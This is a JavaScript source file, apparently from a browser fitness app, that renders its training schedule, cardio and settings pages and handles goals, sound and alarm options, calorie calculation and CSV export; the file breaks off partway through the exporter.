const _nextWeek = () => { const { program: p, currentWeek: w } = state, total = p.totalWeeks || 16; return p.ended || w >= total && !(p.weekOf > keyOf(_monday())) ? null : p.weekOf > keyOf(_monday()) ? w : w + 1; };
const _slots = () => WEEK.map((day) => (state.program?.splitDays || []).find((d) => d?.day === day) || { day, type: 'rest', label: 'Rest' });
// Which cardio a cardio day is: the long one on the long day, else in turn.
function _cardioFor(slot, cardio) {
  const l = (state.program.cardioPrescriptions || []).filter((c) => c?.duration); if (!l.length) return null;
  const by = (re) => l.find((c) => re.test(`${c.type} ${c.label}`));
  return /long/i.test(slot.label) ? by(/steady|long/i) || l.at(-1) : /zone 2/i.test(slot.label) ? by(/zone 2|easy/i) || l[0] : l[cardio.indexOf(slot) % l.length];
}
const _dashes = (t) => String(t ?? '').replace(/\s*→\s*/g, ', then ');
function _dayInfo(day, week) {
  const next = week === 1, slots = _slots(), slot = slots.find((d) => d.day === day), i = WEEK.indexOf(day), date = _weekKey(week); date.setDate(date.getDate() + i);
  const t = planNow(), phase = next ? phaseOfWeek(_nextWeek() || state.currentWeek, state.program.totalWeeks || 16) : state.currentPhase, now = !next && i === dayIndex(new Date()), key = localDateStr(date);
  const w = slot.type === 'strength' ? state.program.phaseWorkouts?.[phaseKey(phase)]?.[day] : null;
  const fit = w?.exercises?.length ? fitToday(w.exercises, now || (!next && t.picked && t.day === day) ? { grow: true } : { plan: true }) : null;
  const cardio = slot.type === 'cardio' ? _cardioFor(slot, slots.filter((d) => d.type === 'cardio')) : null;
  const moved = slot.type === 'cardio' && !next && [...(state.cardioLog || []), ...(state.activityLog || [])].some((c) => c?.date && (/T/.test(c.date) ? localDateStr(new Date(c.date)) : c.date) === key);
  const since = Math.max(Number(state.program.createdAt) || 0, Number(state.program.since) || 0);
  const done = next ? null : slot.type === 'strength' ? t.done[day] || null : moved ? key : null;
  return { slot, day, date, key, phase, now, next, w, fit, cardio, done, picked: !next && t.picked && t.day === day, late: !next && !done && !!fit && i < dayIndex(new Date()) && (!since || key >= keyOf(since)) };
}
const _dayFacts = (d) => (d.fit ? `${d.fit.list.length} exercises, ${estMinutes(d.fit.list)} min` : d.slot.type === 'strength' ? 'No exercises yet' : d.cardio ? `${d.cardio.type === 'Zone 2 Easy Run' ? 'Easy run' : d.cardio.type}, ${d.cardio.duration}, ${d.cardio.hrRange}` : d.slot.type === 'cardio' ? 'Anything easy, or a day off' : 'A walk or some stretching, if you like');
function _dayRow(d) {
  const at = `<span class="sc-day"><b>${d.day.slice(0, 3)}</b>${d.date.getDate()}</span>`, rest = !d.fit && !d.cardio;
  const end = d.done ? '<span class="pg-tick" role="img" aria-label="Done">✓</span>' : d.picked ? '<span class="tag">Picked for today</span>' : d.now ? '<span class="tag">Today</span>' : d.late ? '<span class="sc-late">Still to do</span>' : rest ? '' : icon('chevron-right');
  const main = `${at}<span class="ex-row-main"><span class="ex-row-name">${d.slot.label || d.day}</span><span class="ex-row-sub">${_dayFacts(d)}</span></span>${end}`;
  return rest ? `<div class="log-row sc-rest">${main}</div>` : `<button class="log-row" onclick="scheduleOpen('${d.day}', ${d.next ? 1 : 0})">${main}</button>`;
}
export function renderSchedule() {
  const { profile, program, currentPhase, currentWeek } = state;
  if (!profile || !program) return '<p class="dim">No program found.</p>';
  const total = program.totalWeeks || 16, week = WEEK.map((d) => _dayInfo(d, 0)), lift = week.filter((d) => d.slot.type === 'strength'), n = lift.filter((d) => d.done).length;
  const soon = program.weekOf > keyOf(_monday()), nw = _nextWeek(), next = nw ? WEEK.map((d) => _dayInfo(d, 1)) : [], np = nw && phaseOfWeek(nw, total), lead = nextSession();
  return `${pageHeader('Schedule', { sub: program.ended ? `All ${total} weeks are done` : soon ? `Week ${currentWeek} of ${total} starts on Monday` : `Week ${currentWeek} of ${total}, ${PHASE_NAMES[currentPhase - 1].toLowerCase()} phase` })}
${lead ? `<p class="sc-lead">Today leads with ${lead.prog.name}. These are your other workouts. <button class="sec-link" onclick="navigate('programs')">See the program</button></p>` : ''}
<div class="sc-weeks">
<section class="card list-card sc-week"><div class="card-head"><h2>This week</h2><span>${n} of ${lift.length} done</span></div>${week.map(_dayRow).join('')}</section>
${nw ? `<details class="card list-card sc-week hist-m" ${window.innerWidth >= 1100 ? 'open' : ''}><summary><h2>Next week</h2><span>${np !== currentPhase ? `${PHASE_NAMES[np - 1]} phase begins` : `${next.filter((d) => d.fit).length} workouts`}</span></summary>${next.map(_dayRow).join('')}</details>` : ''}
</div>
<div class="sc-acts"><button class="btn btn-secondary btn-lg" onclick="daysSheet()">Change days</button><button class="btn btn-secondary btn-lg" onclick="schedulePhase()">Phase and week</button></div>`;
}
window.schedulePhase = () => { _planOpen = true; window.navigate('workout'); setTimeout(() => document.querySelector('#page-workout .wo-plan')?.scrollIntoView({ block: 'center' }), 60); };
window.scheduleOpen = (day, week = 0) => {
  if (!WEEK.includes(day)) return;
  const d = _dayInfo(day, week ? 1 : 0), when = d.date.toLocaleDateString('en-US', { weekday: 'long', month: 'long', day: 'numeric' });
  if (d.cardio) {
    const c = d.cardio, li = (k, v) => (v ? `<li><span>${k}</span>${v}</li>` : '');
    return sheet({ id: 'sched', title: d.slot.label, width: 480, body: `<p class="wk-when">${when}</p><p class="pg-lead">${_dashes(c.desc)}</p><ul class="pg-miles">${li('How long', c.duration)}${li('Heart rate', c.hrRange)}${li('Effort', c.zone)}${li('How often', String(c.frequency || '').replace('×/week', ' times a week'))}</ul>${c.type === 'Zone 2 Easy Run' ? '<p class="dim fs14">A bike, a row or a brisk walk does the same job.</p>' : ''}`,
      foot: d.next ? '' : d.done ? `<button class="btn btn-secondary btn-lg w100" onclick="closeSheet('sched');navigate('past')">See what you did</button>` : d.now ? `<button class="btn btn-fire btn-lg w100" onclick="closeSheet('sched');navigate('run')">Start activity</button>` : '' });
  }
  if (!d.fit) return;
  const on = document.body.classList.contains('session-on'), btn = (c, l, fn) => `<button class="btn btn-${c} btn-lg w100" onclick="closeSheet('sched');${fn}">${l}</button>`;
  sheet({ id: 'sched', title: d.slot.label, width: 560, body: `<p class="wk-when">${when}<span>${d.done && d.done !== d.key ? `Done on ${new Date(`${d.done}T12:00:00`).toLocaleDateString('en-US', { weekday: 'long' })}` : d.done ? 'Done' : d.late ? 'Still to do' : ''}</span></p>${sessionStatsHTML(d.fit.list, { adjust: false })}${fitNoteHTML(d.fit)}${sessionBriefHTML(d.fit.list)}${exListHTML(d.fit.list)}`,
    foot: d.next ? '' : d.done ? btn('secondary', 'See what you did', `histDay('${d.done}')`) : on ? btn('fire', 'Back to your workout', 'openWorkout()') : d.now || d.picked ? btn('fire', 'Start workout', `scheduleStart('${day}')`) : btn('fire', 'Do it today', `scheduleToday('${day}')`) });
};
window.scheduleStart = (day) => { const d = WEEK.includes(day) && _dayInfo(day, 0); if (d?.fit) window.startActiveWorkout(`${day}-phase${d.phase}`, d.w.label || d.slot.label, forLogger(d.fit.list), 'strength'); };
window.scheduleToday = (day) => { window.navigate('workout'); window.pickSession(day); };

// ── WORKOUT HISTORY · CARDIO ──
window.historyClear = async () => { const n = state.workoutLog.length; if (await sure(`Delete all ${n} workout${n === 1 ? '' : 's'} from your history? Their sets and your records go too. This cannot be undone.`)) window.clearWorkoutLog(); };
export function renderCardio() {
  const n = state.cardioLog.length;
  return `
${pageHeader('Cardio', { sub: n ? `${n} session${n === 1 ? '' : 's'} logged` : 'Runs, rides, swims and rows' })}
<div id="cardio-section">${renderCardioLog()}</div>`;
}

// ── SETTINGS ──
// Goals change the calorie target at once. Workouts are only rebuilt when asked,
// because that swaps the exercises in them.
function _goalsHTML(profile) {
  const goals = goalsOf(profile), built = goalsOf(state.program?.profile);
  const stale = state.program?.profile && state.program.splitDays?.length && built.join() !== goals.join();
  // Plans made before v3.52 could hold an empty day, or lifts for kit the person
  // does not have. They keep their plan, but are offered a working one.
  const owned = toItemSet(profile.equipment || 'full_gym');
  const broken = Object.values(state.program?.phaseWorkouts || {}).some((ph) => Object.values(ph || {}).some((d) => Array.isArray(d?.exercises) && (!d.exercises.length || d.exercises.some((e) => EXERCISES[e?.id] && !exerciseAvailable(EXERCISES[e.id], owned, e.id)))));
  const why = stale ? `Your workouts still follow: ${goalNames(state.program.profile).toLowerCase()}.` : 'Some of your workouts are empty or need equipment you do not have.';
  return `
<div class="goal-edit" id="goal-edit">
  <div class="label" id="goal-edit-l">Goals (pick any)</div>
  <div class="seg" role="group" aria-labelledby="goal-edit-l">${GOAL_OPTIONS.map((o) => `<button class="seg-btn ${goals.includes(o.id) ? 'active' : ''}" data-goal="${o.id}" aria-pressed="${goals.includes(o.id)}" onclick="toggleGoal('${o.id}')">${o.label}</button>`).join('')}</div>
  <p class="goal-note">${goalNotes(goals, profile.level, profile).join('; ').replace(/^./, (c) => c.toUpperCase())}.</p>
  ${stale || broken ? `<div class="goal-stale"><p>${why} Updating them picks new exercises. Your schedule, week and history stay.</p><button class="btn btn-secondary" onclick="rebuildForGoals()">Update my workouts</button></div>` : ''}
</div>`;
}
export function renderSettings() {
  const { profile } = state;

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Account</div>
  <h1 class="display page-title">Settings</h1>
  <div class="page-sub">Manage your program, profile &amp; data</div>
</div>

${(() => {
  // Install-to-phone card. Hidden once running as an installed app.
  if (typeof window !== 'undefined' && window.isStandalone && window.isStandalone()) return '';
  const canPrompt = typeof window !== 'undefined' && window.canInstallApp && window.canInstallApp();
  const ios = typeof window !== 'undefined' && window.isIOS && window.isIOS();
  const body = canPrompt
    ? `<button class="btn btn-fire" onclick="installApp()">📲 Install App</button>
       <div class="muted fs12 mt-2">Adds Forge to your home screen — full-screen, works offline.</div>`
    : ios
      ? `<div class="fs13">Tap the <strong>Share</strong> icon in Safari, then <strong>“Add to Home Screen.”</strong></div>
         <div class="muted fs12 mt-2">Forge opens full-screen from your home screen and works offline.</div>`
      : `<div class="fs13">In your browser menu, choose <strong>“Install app”</strong> or <strong>“Add to Home Screen.”</strong></div>
         <div class="muted fs12 mt-2">Forge opens full-screen from your home screen and works offline.</div>`;
  return `
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Install on your phone</div>
  ${body}
</div>`;
})()}

<div class="g2 mb24" style="margin-bottom:24px">
  <div class="card">
    <div class="sec-head" style="margin-bottom:16px">Your profile</div>
    ${profile ? `
      ${_goalsHTML(profile)}
      <div style="display:flex;flex-direction:column;gap:10px">
        ${[
          ['Name',       displayName()],
          ['Level',      levelLabel(profile.level)],
          ['Equipment',  equipLabel(profile.equipment) || '—'],
          ['Training days', `${profile.daysPerWeek} a week <button class="sec-link" onclick="daysSheet()">Change</button>`],
          ['Bodyweight', profile.weight ? formatWeight(profile.weight) : 'Not set'],
          ['BMR',        profile.bmr  ? `${profile.bmr} kcal/day` : 'Not set'],
          ['TDEE',       profile.tdee ? `${profile.tdee} kcal/day` : 'Not set'],
        ].map(([k,v]) => `
          <div style="display:flex;justify-content:space-between;font-size:14px;padding:8px 0;border-bottom:1px solid var(--border)">
            <span class="muted">${k}</span>
            <span style="font-weight:500">${v}</span>
          </div>
        `).join('')}
      </div>
    ` : '<div class="dim fs13">No profile set</div>'}
  </div>

  <div class="card">
    <div class="sec-head" style="margin-bottom:16px">Actions</div>
    <div style="display:flex;flex-direction:column;gap:10px">
      <button class="btn btn-ghost w100" onclick="navigate('equipment')">🎒 Edit Equipment / Gym Profiles</button>
      <button class="btn btn-ghost w100" onclick="navigate('onboard')">↺ Redo Quiz (New Program)</button>
      <button class="btn btn-ghost w100" onclick="navigate('builder')">✏ Manual Builder</button>
      <button class="btn btn-danger w100" onclick="resetAsk()">Reset all data</button>
    </div>
  </div>
</div>

<!-- YOUR DATA -->
${keepCardHTML()}
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:10px">Import and export</div>
  <button class="btn btn-secondary w100" onclick="openImportDialog()">Import from other apps</button>
  <div class="muted fs12" style="margin-top:8px">Apple Health, Strava, Garmin, Strong, Hevy, FitNotes</div>

  <div style="margin-top:20px">
    <div class="label" style="margin-bottom:10px">Export CSV</div>
    <div style="display:flex;gap:8px;flex-wrap:wrap">
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('food')">📊 Food Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('sleep')">📊 Sleep Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('activity')">📊 Activity Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('body')">📊 Body Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('metrics')">📊 Custom Metrics</button>
    </div>
  </div>
</div>

<!-- APPEARANCE / THEMES -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Theme</div>
  ${THEMES.map(([kind, list, scene]) => `<h3 class="theme-kind">${kind}</h3><div class="theme-picker">${list.map((t) => themeTile(t, scene)).join('')}</div>`).join('')}
</div>

<!-- WORKOUT SETTINGS -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Workout settings</div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Default Rest Time</div>
      <div class="muted fs11" style="margin-top:2px">Auto-starts after each logged set</div>
    </div>
    <select class="form-input" aria-label="Default rest time" style="width:120px" onchange="saveRestSetting(this.value)">
      ${[['60','60 sec'],['90','90 sec'],['120','2 min'],['180','3 min'],['300','5 min']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.restSeconds ?? 90) == v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Progression Scheme</div>
      <div class="muted fs11" style="margin-top:2px">How the app suggests your next weight</div>
    </div>
    <select class="form-input" aria-label="Progression scheme" style="width:150px" onchange="setProgression(this.value)">
      ${[['double','Double progression'],['linear','Linear (add each time)'],['greyskull','Greyskull LP'],['none','None: repeat last time']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.progression || 'double') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Weight Units</div>
      <div class="muted fs11" style="margin-top:2px">How weights are shown across the app</div>
    </div>
    <select class="form-input" aria-label="Weight unit" style="width:120px" onchange="setWeightUnit(this.value)">
      ${[['lbs','Pounds (lbs)'],['kg','Kilograms (kg)']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.weightUnit || 'lbs') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Distance Units</div>
      <div class="muted fs11" style="margin-top:2px">Cardio and activity distances and pace</div>
    </div>
    <select class="form-input" aria-label="Distance unit" style="width:120px" onchange="setDistanceUnit(this.value)">
      ${[['miles','Miles (mi)'],['km','Kilometres (km)']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.distanceUnit === 'km' ? 'km' : 'miles') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Forge Rank</div>
      <div class="muted fs11" style="margin-top:2px">XP, levels, daily quests, badges and celebrations</div>
    </div>
    <button class="seg-btn ${state.settings?.gamify !== false ? 'active' : ''}" onclick="setGamify(${state.settings?.gamify === false})">${state.settings?.gamify !== false ? 'On' : 'Off'}</button>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Weekly Training Goal</div>
      <div class="muted fs11" style="margin-top:2px">Training days a week that keep your weekly streak alive</div>
    </div>
    <select class="form-input" aria-label="Weekly training goal" style="width:120px" onchange="setWeeklyGoal(this.value)">
      ${[1,2,3,4,5,6,7].map(n => `<option value="${n}" ${weeklyGoal() === n ? 'selected' : ''}>${n} day${n > 1 ? 's' : ''}</option>`).join('')}
    </select>
  </div>
</div>

${_choicesCardHTML()}

${_soundCardHTML()}

<!-- BMR / NUTRITION TARGETS -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Nutrition profile (for calorie targets)</div>
  <div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(160px,1fr));gap:12px;margin-bottom:16px">
    <div>
      <label class="label">Height (ft)</label>
      <input type="number" id="pf-ft" class="form-input" placeholder="5" min="3" max="8" value="${profile?.heightFt || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Height (in)</label>
      <input type="number" id="pf-in" class="form-input" placeholder="10" min="0" max="11" value="${profile?.heightIn || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Bodyweight (${weightUnitLabel()})</label>
      <input type="number" id="pf-weight" class="form-input" placeholder="${weightUnitLabel() === 'kg' ? '80' : '180'}" value="${profile?.weight ? toDisplayWeight(profile.weight) : ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Age</label>
      <input type="number" id="pf-age" class="form-input" placeholder="28" min="13" max="100" value="${profile?.age || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Sex</label>
      <select id="pf-sex" class="form-input" style="width:100%;margin-top:4px">
        <option value="">Select...</option>
        <option value="male"   ${profile?.sex === 'male'   ? 'selected' : ''}>Male</option>
        <option value="female" ${profile?.sex === 'female' ? 'selected' : ''}>Female</option>
      </select>
    </div>
    <div style="grid-column:1/-1">
      <label class="label">Activity level</label>
      <select id="pf-activity" class="form-input" style="width:100%;margin-top:4px">
        <option value="">Select...</option>
        ${Object.entries(ACTIVITY_MULTIPLIERS).map(([id, a]) => `
          <option value="${id}" ${profile?.activityLevel === id ? 'selected' : ''}>${a.label} — ${a.desc}</option>
        `).join('')}
      </select>
    </div>
  </div>
  <button class="btn btn-fire" onclick="saveBMR()">Calculate &amp; Save BMR/TDEE</button>
  ${profile?.tdee ? `<div class="muted fs12" style="margin-top:8px">${profile.bmr ? `Burned at rest: ${profile.bmr.toLocaleString()} kcal. ` : ''}Burned in a day: ${profile.tdee.toLocaleString()} kcal</div>` : ''}
</div>

<div class="alert alert-neutral">
  <span>ℹ️</span>
  <span class="fs13">All data is stored locally in your browser. Nothing is sent to any server.</span>
</div>
`;
}

// ── GLOBAL HANDLERS ──

function _refreshGoals(focusId) {
  const el = document.getElementById('goal-edit');
  if (el) el.outerHTML = _goalsHTML(state.profile);
  if (focusId) document.querySelector(`#goal-edit [data-goal="${focusId}"]`)?.focus({ preventScroll: true });
}
window.toggleGoal = (id) => {
  const cur = goalsOf(state.profile);
  const next = cur.includes(id) ? cur.filter((x) => x !== id) : [...cur, id];
  if (!next.length) { toast('Keep at least one goal.'); return; }
  setGoals(next);
  _refreshGoals(id);
};
window.rebuildForGoals = () => {
  const p = state.program, pr = state.profile, goals = goalsOf(pr);
  const before = { phaseWorkouts: p.phaseWorkouts, targets: p.targets, profile: p.profile };
  p.phaseWorkouts = buildPhaseWorkouts(pr.equipment || 'full_gym', pr.level || 'intermediate', goals, p.splitDays);
  p.targets = buildTargets(goals);
  p.profile = { ...p.profile, goals, goal: goals[0] };
  save(); _refreshGoals();
  toast('Workouts updated for your goals.', { action: { label: 'Undo', fn: () => { Object.assign(state.program, before); save(); _refreshGoals(); } } });
};

window.saveRestSetting = (val) => {
  state.settings.restSeconds = parseInt(val);
  save();
};

window.setProgression = (val) => {
  state.settings.progression = ['double','linear','greyskull','none'].includes(val) ? val : 'double';
  save();
};

// ── SOUND AND ALARMS ──
const _IPHONE = /iP(hone|ad|od)/.test(navigator.userAgent) || (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
// Warm-ups, and every exercise the person has said more, less or never to.
function _choicesCardHTML() {
  const on = state.settings?.autoWarmup !== false;
  const rows = Object.entries(state.exPrefs || {}).filter(([id]) => EXERCISES[id]).sort((a, b) => a[1].localeCompare(b[1]) || EXERCISES[a[0]].name.localeCompare(EXERCISES[b[0]].name));
  const say = { more: 'More often', less: 'Less often', never: 'Never' };
  return `<div class="card mb24 snd-card" id="choices-card" style="margin-bottom:24px">
  <div class="sec-head">Building your workouts</div>
  <div class="snd-row"><div><div class="snd-name">Add warm-up sets</div><div class="snd-note">Lighter sets before your first heavy lift for each muscle</div></div><button class="switch" role="switch" aria-checked="${on}" aria-label="Add warm-up sets" onclick="setAutoWarmup(${!on})"><i></i></button></div>
  <div class="snd-row"><div><div class="snd-name">Let check-ins change my sets</div><div class="snd-note">After a workout you say how much it was; your plan gets a set more or fewer</div></div><button class="switch" role="switch" aria-checked="${state.settings?.autoSets !== false}" aria-label="Let check-ins change my sets" onclick="setAutoSets(${state.settings?.autoSets === false})"><i></i></button></div>
  <div class="snd-row is-stack"><div><div class="snd-name">Exercise choices</div><div class="snd-note">${rows.length ? 'What you asked to see more, less or never.' : 'Open any exercise and choose More, Less or Never under “Suggest this”.'}</div></div>
  ${rows.map(([id, v]) => `<div class="pref-row"><button class="sec-link" onclick="openExDetail('${id}')">${EXERCISES[id].name}</button><span>${say[v]}</span><button class="btn btn-secondary btn-sm" onclick="choiceReset('${id}')" aria-label="Back to normal: ${EXERCISES[id].name}">Reset</button></div>`).join('')}</div>
</div>`;
}
const _redrawChoices = () => { const el = document.getElementById('choices-card'); if (el) el.outerHTML = _choicesCardHTML(); };
window.setAutoWarmup = (v) => { state.settings.autoWarmup = !!v; save(); cue('select'); _redrawChoices(); };
window.setAutoSets = (v) => { state.settings.autoSets = !!v; save(); cue('select'); _redrawChoices(); };
window.choiceReset = (id) => { setExPref(id, null); _redrawChoices(); };

function _soundCardHTML() {
  const S = state.settings || {}, on = S.sound !== false, buzz = S.haptics !== false;
  const row = (name, note, ctl, stack) => `<div class="snd-row${stack ? ' is-stack' : ''}"><div><div class="snd-name">${name}</div>${note ? `<div class="snd-note">${note}</div>` : ''}</div>${ctl}</div>`;
  const sw = (key, val, label) => `<button class="switch" role="switch" aria-checked="${val}" aria-label="${label}" onclick="setSound('${key}', ${!val})"><i></i></button>`;
  const pick = (key, opts, label) => `<div class="snd-chips" role="group" aria-label="${label}">${opts.map(([v, t]) => `<button class="seg-btn${setting(key) === v ? ' active' : ''}" aria-pressed="${setting(key) === v}" onclick="setSound('${key}', '${v}')">${t}</button>`).join('')}</div>`;
  return `
<div class="card mb24" id="sound-card" style="margin-bottom:24px">
  <div class="sec-head">Sound and alarms</div>
  ${row('Sound', '', sw('sound', on, 'Sound'))}
  ${on ? `
  ${row('Volume', 'On top of your phone’s own volume', `<input type="range" class="snd-range" min="10" max="100" step="5" value="${setting('volume')}" aria-label="Volume" oninput="setVolume(this.value)" onchange="setVolume(this.value, true)">`)}
  ${row('Alarm', 'At the end of a rest or a timer. Tap one to hear it.', pick('alarm', Object.entries(ALARMS).map(([k, a]) => [k, a.name]), 'Alarm sound'), true)}
  ${row('Ring', '', pick('repeat', [['once', 'Once'], ['three', '3 times'], ['until', 'Until I tap']], 'How often the alarm rings'), true)}
  ${row('3-2-1 countdown', 'Three pips before every change', sw('countdown', setting('countdown'), '3-2-1 countdown'))}
  ${row('Say what’s next', 'Your next set after a rest, and work or rest on timers', sw('voice', setting('voice'), 'Say what is next'))}
  ${canRingSilent() ? row('Ring on silent', 'Plays with the silent switch on. It may pause your music.', sw('ringSilent', setting('ringSilent'), 'Ring on silent')) : ''}` : ''}
  ${row('Flash the screen', 'A signal you can see from the bench', sw('flash', setting('flash'), 'Flash the screen'))}
  ${row('Vibration', _IPHONE ? 'iPhones only allow this for websites up to iOS 26.4, so newer ones stay still' : '', sw('haptics', buzz, 'Vibration'))}
  ${buzz && !_IPHONE ? row('Strength', '', pick('hapticLevel', [['normal', 'Normal'], ['strong', 'Strong']], 'Vibration strength')) : ''}
  ${row('Rest alerts', 'A notification when a rest ends and another app is open', `<button class="switch" role="switch" aria-checked="${!!S.restNotify}" aria-label="Rest alerts" onclick="toggleRestNotify()"><i></i></button>`)}
  <p class="snd-foot">${_IPHONE ? 'A locked iPhone pauses every website, so keep the screen on while you rest. A workout or a timer keeps it on for you.' : 'Alarms still ring with another app open. A workout or a timer keeps the screen on for you.'}</p>
</div>`;
}
const _soundRedraw = () => {
  const el = document.getElementById('sound-card');
  if (!el) return;
  const at = document.activeElement?.getAttribute('aria-label'), text = document.activeElement?.textContent;
  el.outerHTML = _soundCardHTML();
  [...document.querySelectorAll('#sound-card button')].find((b) => (at ? b.getAttribute('aria-label') === at : b.textContent === text))?.focus({ preventScroll: true });
};
window.setSound = (key, val) => {
  if (!['sound', 'alarm', 'repeat', 'countdown', 'voice', 'ringSilent', 'flash', 'haptics', 'hapticLevel'].includes(key)) return;
  state.settings[key] = val;
  save(); applyAudioSettings(); hush();
  _soundRedraw();
  // Every choice answers in kind, so nobody has to start a timer to try it.
  if (key === 'alarm' || key === 'flash' && val) ring();
  else if (key === 'voice' && val) speak('Next: Bench Press, set 3');
  else if (key === 'haptics' && val || key === 'hapticLevel') cue('alarm');
  else if (key === 'countdown' && val) [0, 1, 2].forEach((i) => setTimeout(() => cue('tick'), i * 400));
  else if (key !== 'sound' || val) cue('setDone');
};
window.setVolume = (v, done) => { state.settings.volume = Math.min(100, Math.max(10, +v || 80)); applyAudioSettings(); if (done) { save(); cue('go'); } };

window.toggleRestNotify = async () => {
  const turningOn = !state.settings.restNotify;
  if (turningOn) {
    const perm = await requestNotifyPermission();
    if (perm !== 'granted') {
      toast(perm !== 'unsupported' ? 'Notifications are blocked for this site. Allow them in your browser settings, then try again.'
        : _IPHONE ? 'Add Fitness Forge to your Home Screen first. iPhones only allow notifications from there.' : 'This browser does not support notifications.');
      return;
    }
  }
  state.settings.restNotify = turningOn;
  save();
  _soundRedraw();
};

window.saveBMR = () => {
  const ft       = parseInt(document.getElementById('pf-ft')?.value)       || 0;
  const inches   = parseInt(document.getElementById('pf-in')?.value)       || 0;
  const age      = parseInt(document.getElementById('pf-age')?.value)      || 0;
  const sex      = document.getElementById('pf-sex')?.value;
  const activity = document.getElementById('pf-activity')?.value;
  // Bodyweight lives here too: someone who skipped it during onboarding had
  // no way to set it, and the button reported "BMR: null · TDEE: null".
  const wRaw     = parseFloat(document.getElementById('pf-weight')?.value);
  const weight   = wRaw ? Math.round(toStoredWeight(wRaw)) : 0;

  if (!ft || !age || !sex || !activity || !weight) {
    toast('Please fill in height, bodyweight, age, sex, and activity level', { type: 'danger' });
    return;
  }
  if (weight < 60 || weight > 700 || age < 13 || age > 100 || ft < 3 || ft > 8 || inches < 0 || inches > 11) {
    toast('Those numbers look off — check height, bodyweight and age', { type: 'danger' });
    return;
  }

  const heightCm = Math.round((ft * 12 + inches) * 2.54);
  const patches  = { heightFt: ft, heightIn: inches, height: heightCm, age, sex, activityLevel: activity, weight };
  const tmpProfile = { ...state.profile, ...patches };
  const bmr  = calcBMR(tmpProfile);
  const tdee = calcTDEE(bmr, activity);
  const macros = state.profile ? calcMacros(tdee, goalsOf(state.profile), weight, { ...state.profile, weight }) : null;

  updateProfile({ ...patches, bmr, tdee, ...(macros || {}) });

  const btn = document.querySelector('[onclick="saveBMR()"]');
  if (btn) {
    btn.textContent = `✓ Saved! BMR: ${bmr} · TDEE: ${tdee}`;
    btn.style.background = 'var(--forge-green)';
    btn.style.color = 'var(--bg)';
    setTimeout(() => {
      btn.textContent = 'Calculate & Save BMR/TDEE';
      btn.style.background = '';
      btn.style.color = '';
      const el = document.getElementById('page-settings');
      if (el) el.innerHTML = renderSettings();
    }, 2000);
  }
};

window.exportCSV = (type) => {
  // The LOCAL calendar day a timestamp falls on. Slicing the ISO string gives
  // the UTC day, so an 11pm weigh-in in California exported as tomorrow.
  const localDay = (v) => {
    const s = String(v || '');
    if (/^\d{4}-\d{2}-\d{2}$/.test(s)) return s;
    const t = Date.parse(s);
    if (!Number.isFinite(t)) return s.slice(0, 10);
    const d = new Date(t);
    return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
  };
  const exporters = {
    food: () => {
      const rows = [['Date','Meal','Name','Calories','Protein','Carbs','Fat']];
      state.nutritionLog.forEach(day => {
        (day.entries || []).forEach(e => {
          rows.push([day.date, e.meal || '', e.name || '', e.calories || 0, e.protein || 0, e.carbs || 0, e.fat || 0]);
        });
      });
      return rows;
    },
    sleep: () => {
      const rows = [['Date','Bedtime','WakeTime','Duration(h)','Quality','Score','Notes']];
      state.sleepLog.forEach(e => {
        rows.push([e.date, e.bedtime, e.wakeTime, e.durationHours, e.quality, e.score, e.notes || '']);
      });
      return rows;
    },
    body: () => {
      // Canonical units (lbs, inches), labelled, so a re-import or a
      // spreadsheet never has to guess which unit a number was in.
      const M = ['chest','waist','hips','leftArm','rightArm','leftThigh','neck'];
      const rows = [['Date','Weight(lbs)','BodyFat(%)', ...M.map((m) => `${m}(in)`), 'Notes']];
      state.bodyLog.forEach(e => {
        rows.push([localDay(e.date), e.weight ?? '', e.bodyFatPct ?? '',
          ...M.map((m) => e.measurements?.[m] ?? ''), e.notes || '']);
      });
      return rows;
    },
    metrics: () => {
      const rows = [['Date','Metric','Value','Unit']];
      state.metricLog.forEach(e => {
        const d = state.metricDefs[e.metric];
